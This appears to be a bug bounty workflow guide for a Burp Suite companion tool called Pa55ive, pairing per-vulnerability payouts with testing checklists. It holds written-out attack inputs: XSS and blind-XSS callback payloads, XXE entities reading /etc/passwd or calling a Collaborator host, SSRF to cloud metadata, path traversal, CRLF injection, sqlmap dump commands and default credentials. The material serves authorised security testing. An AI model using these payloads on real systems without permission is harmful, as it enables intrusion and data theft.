# Pa55ive — Bug Bounty Workflow (SRT Edition)

> Treat Pa55ive as your always-on passive analyst running alongside Burp Suite Pro.
> It does not replace Burp, SQLMap, or manual logic testing — it enriches everything
> you already do by automatically analysing traffic you browse through anyway.

---

## SRT Payout Quick Reference

| Finding | Payout | Pa55ive Coverage |
|---|---|---|
| DOM-Based XSS | $775 | ✅ Auto-flagged (DOM sink detection) |
| Blind XSS | $880 | ⚙️ Guided (flags JS sinks; manual payload required) |
| Reflected XSS | $330 | ✅ Auto-flagged + scored (context/CSP/WAF) |
| Web Cache Poisoning | — | ✅ Passive flag (cache headers detected) |
| CSS Injection / HTML Spoof | $330 / $200 | ⚙️ Guided (reflected input flagged) |
| CSRF High | $500 | ✅ Auto-flagged (POST without token + missing SameSite) |
| CSRF Low | $400 | ✅ Auto-flagged |
| SSRF Full | $1500 | ⚙️ Guided (redirect params flagged; Collaborator needed) |
| SSRF Limited | $500 | ⚙️ Guided |
| Unrestricted File Upload | $180 | ✅ Auto-flagged |
| SQL Injection Full | $3000 | ✅ Active scan (error-based + time-based) |
| SQL Injection Partial | $1500 | ✅ Active scan |
| Path Traversal / LFI | $850 | ✅ Auto-flagged (file params + traversal patterns) |
| CRLF Injection | $300 | ✅ Auto-flagged |
| Host Header / Mail Relay | $400 | ✅ Auto-flagged (reflection in Location/body) |
| XXE Full | $1500 | ✅ Passive flag (XML body detected) |
| XXE Limited | $500 | ✅ Passive flag |
| Bypass Client-Side Validation | $150 | ⚙️ Guided (param miner finds hidden params) |
| Account Enumeration | $150 | ⚠️ Manual |
| Default Credentials Admin | $700 | ⚠️ Manual |
| Session Fixation | $100 | ⚠️ Manual |
| Captcha Bypass | $200 | ⚠️ Manual |
| AWS S3 Misconfiguration | $450 | ✅ Auto-flagged (S3 URLs extracted) |
| Dependency Confusion | $750 | ⚠️ Manual |
| Access Control (Admin R/W) | $800 | ⚙️ Guided (numeric IDs flagged) |
| IDOR Read+Write | $600 | ⚙️ Guided |
| IDOR Read Only | $500 | ⚙️ Guided |
| Login Auth Bypass | $850 | ⚠️ Manual |
| 2FA/MFA Bypass | $500 | ⚠️ Manual |
| SSO Bypass | $750 | ⚠️ Manual |
| JWT Attack | — | ✅ Auto-flagged (token detected) |

**Legend:**
- ✅ Auto-flagged — Pa55ive detects and flags automatically while you browse
- ⚙️ Guided — Pa55ive identifies the target/surface; you confirm and exploit manually
- ⚠️ Manual — requires manual testing, multiple accounts, or out-of-band interaction

---

## Phase 1 — Setup (5 min, once per target)

```
1. Start Pa55ive
   Linux/Kali:  bash start.sh
   Windows:     double-click start.bat

2. Open Dashboard: http://localhost:5173

3. Load Pa55ive.jar in Burp Suite
   Extensions → Add → Java → Pa55ive.jar

4. In Pa55ive Settings:
   - Add target to Scope (e.g. example.com)
   - Enable modules: rule_engine ✓  js_analysis ✓  sqli ✓  param_miner ✓
   - Leave AI off unless Ollama is running

5. In Burp, confirm Pa55ive tab shows "Connected"
```

---

## Phase 2 — Passive Browse (30–60 min, logged out + logged in)

**Goal:** Let Pa55ive analyse all traffic automatically while you manually map the app.

### What to browse:
```
□ Full unauthenticated walkthrough
    - Landing page, login, registration, password reset, "forgot password"
    - Any public-facing pages, API docs, static assets

□ Full authenticated walkthrough (each role if multiple)
    - Every function: create, read, update, delete, export
    - Profile settings, account management, billing
    - Admin panel (if accessible)
    - Any file upload forms
    - Password change, email change, 2FA setup

□ Specifically trigger:
    - Search/filter forms (reflection → XSS candidates)
    - URL parameters with IDs (IDOR candidates)
    - Any redirect flows (?next=, ?return=, ?url=)
    - Forms that submit to third-party services
    - Anything that sends email (password reset is highest value)
```

### Burp tips during browse:
```
- Use Burp's browser (pre-configured proxy)
- Don't skip errors — 400/500 responses often leak tech stack info
- Open JS files directly in the browser — Pa55ive analyses each one
- Intercept and forward (don't drop) to capture everything
```

---

## Phase 3 — Dashboard Review (15–30 min)

After browsing, work through Pa55ive's tabs:

### 3a. Findings tab
```
□ Sort by HIGH confidence first
□ For each XSS finding:
    - Check the exploitability score and context (JS / HTML body / attribute)
    - Look at the CSP evaluator link — if CSP is weak or absent, prioritise
    - Use the suggested payloads from the detail panel
    - WAF detected? Try bypass techniques (event handlers, encoding, polyglots)
□ For each CSRF finding:
    - Confirm the request is state-changing (changes data, not just reads)
    - Check if the app uses SameSite cookies — medium/low confidence may be FP
    - Test: remove CSRF token (if any) → does it still succeed?
□ For CORS findings:
    - Reflected origin + Allow-Credentials = high priority → test data theft
□ For Host Header Injection:
    - Trigger the password reset flow → inspect the link in the email
    - If link contains your Host value → confirmed, worth $400
□ For Path Traversal (low confidence):
    - Try ../../../../etc/passwd and Windows equivalents manually
    - Check for LFI: include=/etc/passwd, file=../../config
□ For S3 Exposure:
    - Copy the aws CLI command from the finding details and run it
    - If bucket is publicly listable → AWS misconfiguration ($450)
□ For CRLF:
    - Inject %0d%0aSet-Cookie:%20pa55ive=1 in the flagged param
    - Check response headers for the injected cookie
□ Mark false positives with the FP button to reduce noise
```

### 3b. JS Analysis tab
```
□ Filter to "secret" findings — API keys, tokens, credentials in JS
□ Filter to "endpoint" findings:
    - Endpoints marked "unauthenticated" — test each one without a session
    - Endpoints on /admin/, /internal/, /debug/ paths → access control test
□ Filter to "sink" findings — DOM XSS candidates:
    - innerHTML, document.write, eval with user-controlled data → test manually
□ Check "obfuscation" findings — obfuscated JS often hides sensitive logic
□ Look for sourcemap findings — these often expose full source code
```

### 3c. DOM Invader tab
```
□ Every "sink" finding is a DOM XSS candidate:
    - location.hash sinks → test with #<img src=x onerror=alert(1)>
    - postMessage handlers → craft a cross-origin message payload
□ DOM XSS ($775) — if you can control the taint flow from source to sink,
  this is your highest-value client-side finding after Blind XSS
```

### 3d. SQLi tab
```
□ Review any automatic findings (Tier 1 passive flags)
□ For promising requests, click "Scan" to run Tier 2 (error-based)
□ If Tier 2 finds nothing, enable Tier 3 (time-based) in Settings
□ Supplement with SQLMap on any parameter that looks injectable:
    sqlmap -u "https://example.com/page?id=1" --dbs --batch
□ Full confirmed SQLi with db dump = $3000
```

### 3e. Param Miner tab
```
□ Select high-value endpoints (login, search, account functions)
□ For XSS candidates: click Wordlist → Run CeWL on the target first
□ Mine both params and headers
□ Any "header" finding with status/length diff → test for cache poisoning:
    - X-Forwarded-Host reflected? → Host header injection vector
    - X-Forwarded-For reflected? → IP spoofing / bypass
□ Any "param" finding → add to Burp Intruder payload for manual fuzzing
```

---

## Phase 4 — Active Scans

### SQLi
```
□ Run Pa55ive SQLi scan on every parameter with user input
□ Also run: sqlmap -r request.txt --level=5 --risk=3 --dbs
□ Check for:
    - Error messages in response (Tier 1 catch)
    - Boolean-based: true condition vs false condition response diff
    - Time-based: SLEEP(5) / WAITFOR DELAY
```

### SSRF
```
□ For every redirect parameter flagged by Pa55ive (Open Redirect / SSRF):
    - Set up Burp Collaborator or interactsh
    - Inject: ?url=https://YOUR.COLLABORATOR.URL
    - Check Collaborator for DNS/HTTP interaction
    - Limited SSRF ($500): interaction with internal IP (169.254.169.254, 127.0.0.1)
    - Full SSRF ($1500): full response body returned or internal app access
□ AWS metadata target: http://169.254.169.254/latest/meta-data/
```

### XXE
```
□ For every XML upload or XML content-type flagged by Pa55ive:
    - Test: <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    - Out-of-band: <!ENTITY xxe SYSTEM "http://COLLABORATOR">
    - Full XXE ($1500): file contents returned in response
    - Limited ($500): DNS/HTTP interaction confirmed via Collaborator
```

### Blind XSS
```
□ In every input that gets stored and rendered elsewhere:
    - Comment fields, support tickets, profile name, user-agent logging
    - Use XSS Hunter or BXSS payload: <script src="https://your.xsshunter.com/...">
    - Wait 24–48h for callback
    - Blind XSS = $880 (highest client-side payout)
```

---

## Phase 5 — Manual Checks (not automatable)

These cannot be covered by any tool. Require two accounts or manual analysis:

### Access Control / IDOR ($300–$800)
```
□ Two browser sessions: Account A and Account B
□ For every numeric ID Pa55ive flagged (IDOR finding):
    - In Account A: GET /api/user/12345/data
    - Log in as Account B: GET /api/user/12345/data → same result? IDOR
□ Horizontal: same privilege level, different user's data
□ Vertical: lower privilege accessing higher privilege functionality
□ Admin panel: try accessing /admin/* without admin role
□ Mass assignment: POST extra fields (isAdmin=true, role=admin)
```

### Authentication Bypasses ($500–$850)
```
□ SQL truncation: username "admin   "(with spaces, same length as column)
□ Password reset token: brute-forceable? Predictable? Leaked in Referer?
□ JWT: check algorithm (RS256 → HS256 confusion), test alg: none
    (Pa55ive flags JWT presence automatically)
□ OAuth: state parameter missing? → CSRF on auth flow
□ SSO: test SAML signature wrapping, replaying assertions
```

### Account Enumeration ($150)
```
□ Registration: "username already taken" vs "invalid username" →
  different responses = enumerable
□ Password reset: "email sent" vs "no account found" →
  different responses = enumerable
□ Login: different timing for valid vs invalid username
□ Must show meaningful impact (not just "the app tells you if email exists")
```

### Session / Auth
```
□ Session Fixation ($100): set session ID before login, log in,
  check if same session ID is now authenticated
□ 2FA bypass ($500):
    - Skip the 2FA step: go directly to /dashboard after login
    - Reuse previous valid OTP
    - Brute force OTP (6 digits = 1M combinations, check rate limiting)
□ Captcha bypass ($200): replay old captcha value, use empty value,
  test if server-side validation exists
```

### Dependency Confusion ($750)
```
□ Check package.json / requirements.txt / pom.xml in JS analysis findings
□ Look for internal package names (not on public npm/pypi/maven)
□ Register same name on public registry with higher version
□ If app pulls your public package = confirmed ($750)
```

### Default Credentials
```
□ Check /admin, /wp-admin, /phpmyadmin, /manager
□ Try: admin:admin, admin:password, root:root, admin:<domain>
□ Default Credentials Admin = $700, Non-Admin = $250
```

---

## Phase 6 — Triage and Reporting

### Before submitting:
```
□ Confirm the finding is not a false positive (test it fully)
□ Confirm it meets the SRT severity requirement:
    - CSRF: must be state-changing, not just GET
    - SSRF: must show actual interaction (not just SSRF-class param)
    - SQLi Full: must extract actual database content
    - File upload: test that the uploaded file is actually executed/accessible
    - Bypass client-side validation: must be persistent (server accepts it)
    - IDOR: must access another user's personal data
□ Document:
    - Request/response (use Pa55ive's Send to Repeater → screenshot)
    - Proof of impact (screenshot of stolen data, DB dump, file content, etc.)
    - Steps to reproduce
□ Export Pa55ive report: Settings → HTML Report → Print to PDF
    (Attach as supporting evidence alongside your main write-up)
```

### Priority order (by ROI):
```
1. Blind XSS ($880) — set payloads everywhere, check callback next day
2. SQLi Full ($3000) — highest payout, Pa55ive active scan + SQLMap
3. SSRF Full ($1500) — check every redirect param with Collaborator
4. XXE Full ($1500) — check every XML endpoint
5. IDOR/Access Control ($450–$800) — manual with two accounts
6. DOM XSS ($775) — Pa55ive flags sinks, you craft payload
7. Login/Auth Bypass ($850) — manual JWT/OAuth/SAML testing
8. Path Traversal ($850) — Pa55ive flags params, fuzz manually
9. Host Header → Password Reset ($400) — high signal, test early
10. CSRF ($400–500) — Pa55ive flags, quick to confirm
```

---

## Pa55ive Limitations — Know These

| What Pa55ive cannot do | Alternative |
|---|---|
| Confirm SSRF interaction | Burp Collaborator / interactsh |
| Detect Blind XSS | XSS Hunter / BXSS tools |
| Verify IDOR (needs 2 accounts) | Manual, two browser sessions |
| Bypass authentication | Manual |
| Deep SQLi exploitation | SQLMap (`--dbs --dump`) |
| Detect dependency confusion | Manual package name review |
| Crawl SPAs without browsing | You must browse — tool is proxy-passive |
| Test 2FA logic | Manual |

Pa55ive's JS analysis and DOM finding features surface **attack surface you would otherwise miss** — hidden endpoints, DOM sinks in minified code, API keys in JS bundles. That is where it adds the most time savings versus doing everything manually in Burp.
